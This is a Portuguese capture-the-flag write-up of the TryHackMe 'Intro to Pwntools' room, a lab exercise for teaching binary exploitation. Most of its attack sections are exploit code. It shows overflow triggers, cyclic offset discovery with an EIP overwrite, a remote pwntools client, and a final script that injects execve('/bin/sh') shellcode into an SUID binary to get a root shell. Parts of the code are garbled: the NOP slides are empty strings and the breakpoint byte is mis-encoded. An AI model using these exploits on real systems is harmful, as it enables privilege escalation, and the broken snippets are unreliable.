# TryHackMe - Intro to Pwntools

###### Solved by @CupNudous

Este é uma sala de pwn cujo objetivo é aprender sobre ferramentas que facilitem ataques de "Pwn".

## About the challenge

A sala apresenta conceitos fundamentais para exploração binária com `pwntools`: análise de `checksec`, técnicas de overflow (cyclic), exploração remota (networking) e injeção de shellcode (shellcraft). Exemplos práticos usam binários i386 com diferentes hardenings e, em um caso, SUID para escalar para root.

---

## Checksec

**Objetivo:** entender diferenças de proteção (RELRO, Canary, NX, PIE).

Trechos extraídos do binário:

```
intro2pwn1
[*] '/home/buzz/IntroToPwntools/IntroToPwntools/checksec/intro2pwn1'
    Arch:     i386-32-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

```
intro2pwn2
[*] '/home/buzz/IntroToPwntools/IntroToPwntools/checksec/intro2pwn2'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
```

### Resolução funcional / Observações
- `intro2pwn1`: buffer overflow detectado e interrompido pelo *stack smashing detected* (canary presente).  
  Exemplo de gatilho:
  ```bash
  echo "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" | ./intro2pwn1
  # output: *** stack smashing detected ***: <unknown> terminated Aborted (core dumped)
  ```
- `intro2pwn2`: sem canary e sem NX — overflow leva a `Segmentation fault` e é explorável com técnicas clássicas (ret2libc / shellcode).  
  ```bash
  echo "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" | ./intro2pwn2
  # output: Segmentation fault (core dumped)
  ```

---

## Cyclic (overflow controlando EIP)

**Contexto do binário:**
```
intro2pwn3
[*] '/home/buzz/IntroToPwntools/IntroToPwntools/cyclic/intro2pwn3'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE
```

**Permissões:** SUID set (`-rwsrwxr-x`) — executar como dono (`dizmas`) ao rodar.

### Payload de exemplo (descoberta de offset com `cyclic`)
```python
#!/usr/bin/env python
from pwn import *

padding = cyclic(cyclic_find('jaaa'))
eip = p32(0xdeadbeef)   # endereço de exemplo
payload = padding + eip
print(payload)
```

### Resolução funcional
- Gerar `cyclic` até encontrar o padrão que sobrescreve EIP.
- Substituir EIP pelo endereço alvo (ex.: 0x8048536) e passar o payload ao binário:
```python
#!/usr/bin/env python
from pwn import *
padding = cyclic(cyclic_find('jaaa'))
eip = p32(0x8048536)
payload = padding + eip
print(payload)
```
- Executar via pipe (útil quando `gdb` tem problemas com SUID):
```bash
python pwn_cyclic.py | ./intro2pwn3
```
Resultado: flag impressa em stdout (programa explorado com sucesso).

---

## Networking (exploração remota)

**Exemplo de cliente remoto com `pwntools`:**
```python
#!/usr/bin/env python
from pwn import *

connect = remote('127.0.0.1', 1337)
print(connect.recvn(18))

payload = "A" * 32 + p32(0xdeadbeef)
connect.send(payload)

print(connect.recvn(34))
```

### Resolução funcional
Mesma lógica do overflow local: descobrir offset, construir payload, enviar via socket para o serviço remoto e ler a resposta que contém a flag.

---

## Shellcraft (inserção de shellcode / SUID root)

**Tópicos envolvidos:**
- ASLR (Address Space Layout Randomization): aleatoriza layout de memória a cada execução.
- Uso de `NOP` slide + shellcode no stack.
- Encontrar `ESP` e calcular offset relativo.

### Exemplo de exploit com shellcode (debug com breakpoint `0xcc` antes do shellcode)
```python
#!/usr/bin/env python
from pwn import *

padding = cyclic(cyclic_find('taaa'))
eip = p32(0xffffd510 + 200)
nop_slide = "" * 1000
shellcode = "Ì"   # breakpoint durante testes

payload = padding + eip + nop_slide + shellcode
print(payload)
```

### Exploit final (spawn root shell)
```python
#!/usr/bin/env python
from pwn import *

proc = process('./intro2pwnFinal')
proc.recvline()

padding = cyclic(cyclic_find('taaa'))
eip = p32(0xffffd510 + 200)
nop_slide = "" * 1000
shellcode =  "jhh\x2f\x2f\x2fsh\x2fbin\x89\xe3jph\x01\x01\x01\x01\x814\x24ri\x01,1\xc9Qj\x07Y\x01\xe1Qj\x08Y\x01\xe1Q\x89\xe11\xd2j\x0bX\xcd\x80"

payload = padding + eip + nop_slide + shellcode
proc.send(payload)
proc.interactive()
```

### Resultado
- Ao executar, obtém-se shell com privilégios root (binário com SUID) e leitura da flag em `/root/flag.txt`, `gdb` mostra controle sobre `ESP`/`EIP`.